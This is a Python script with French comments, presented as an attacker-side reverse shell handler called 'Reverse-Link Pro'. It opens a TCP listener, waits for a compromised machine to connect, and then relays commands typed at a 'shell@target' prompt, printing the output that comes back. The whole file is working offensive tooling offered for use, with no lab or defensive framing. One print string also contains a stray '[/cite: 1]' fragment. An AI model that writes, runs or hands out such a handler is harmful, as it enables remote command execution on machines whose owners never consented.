#!/usr/bin/env python3
"""
🛡️ Reverse-Link Pro
Gestionnaire de connexion Reverse Shell (Côté Attaquant).
"""

import socket
import sys
import argparse

# ──────────────────────────────────────────────────────────────
# Couleurs ANSI & Style
# ──────────────────────────────────────────────────────────────
class C:
    RESET   = "\033[0m"
    BOLD    = "\033[1m"
    RED     = "\033[38;5;196m"
    GREEN   = "\033[38;5;82m"
    YELLOW  = "\033[38;5;226m"
    BLUE    = "\033[38;5;45m"
    PURPLE  = "\033[38;5;135m"
    GRAY    = "\033[38;5;244m"

BANNER = fr"""
{C.PURPLE}  _____                             {C.BLUE} _      _             _  {C.RESET}
{C.PURPLE} |  __ \                           {C.BLUE}| |    (_)           | | {C.RESET}
{C.PURPLE} | |__) |_____   _____ _ __ ___  {C.BLUE} | |     _ _ __   ___| | {C.RESET}
{C.PURPLE} |  _  // _ \ \ / / _ \ '__/ __| {C.BLUE} | |    | | '_ \ / _ \ | {C.RESET}
{C.PURPLE} | | \ \  __/\ V /  __/ |  \__ \ {C.BLUE} | |____| | | | |  __/ | {C.RESET}
{C.PURPLE} |_|  \_\___| \_/ \___|_|  |___/ {C.BLUE} |______|_|_| |_|\___|_| {C.RESET}
{C.GRAY}          Professional Reverse Shell Handler v1.0{C.RESET}
"""

def start_listener(ip, port):
    # Création du socket TCP
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    
    try:
        server.bind((ip, port))
        server.listen(1)
        print(f" {C.BOLD}[*]{C.RESET} En attente d'une connexion sur {C.YELLOW}{ip}:{port}{C.RESET}...")
        
        client_socket, client_address = server.accept()
        print(f" {C.GREEN}{C.BOLD}[+][/cite: 1] Connexion établie depuis {client_address[0]}{C.RESET}\n")
        
        while True:
            # Récupérer la commande de l'utilisateur
            command = input(f"{C.BOLD}{C.PURPLE}shell@target{C.RESET}:{C.BLUE}~#{C.RESET} ")
            
            if command.lower() in ["exit", "quit"]:
                client_socket.send(b"exit")
                break
                
            if not command.strip():
                continue
                
            # Envoyer la commande à la cible
            client_socket.send(command.encode())
            
            # Recevoir le résultat
            response = client_socket.recv(4096).decode()
            print(response)

    except Exception as e:
        print(f"{C.RED}[!] Erreur : {e}{C.RESET}")
    finally:
        server.close()

def main():
    print(BANNER)
    parser = argparse.ArgumentParser(description="Handler de Reverse Shell")
    parser.add_argument("-l", "--listen", default="0.0.0.0", help="IP d'écoute (défaut: 0.0.0.0)")
    parser.add_argument("-p", "--port", type=int, required=True, help="Port d'écoute")
    args = parser.parse_args()

    start_listener(args.listen, args.port)

if __name__ == "__main__":
    main()
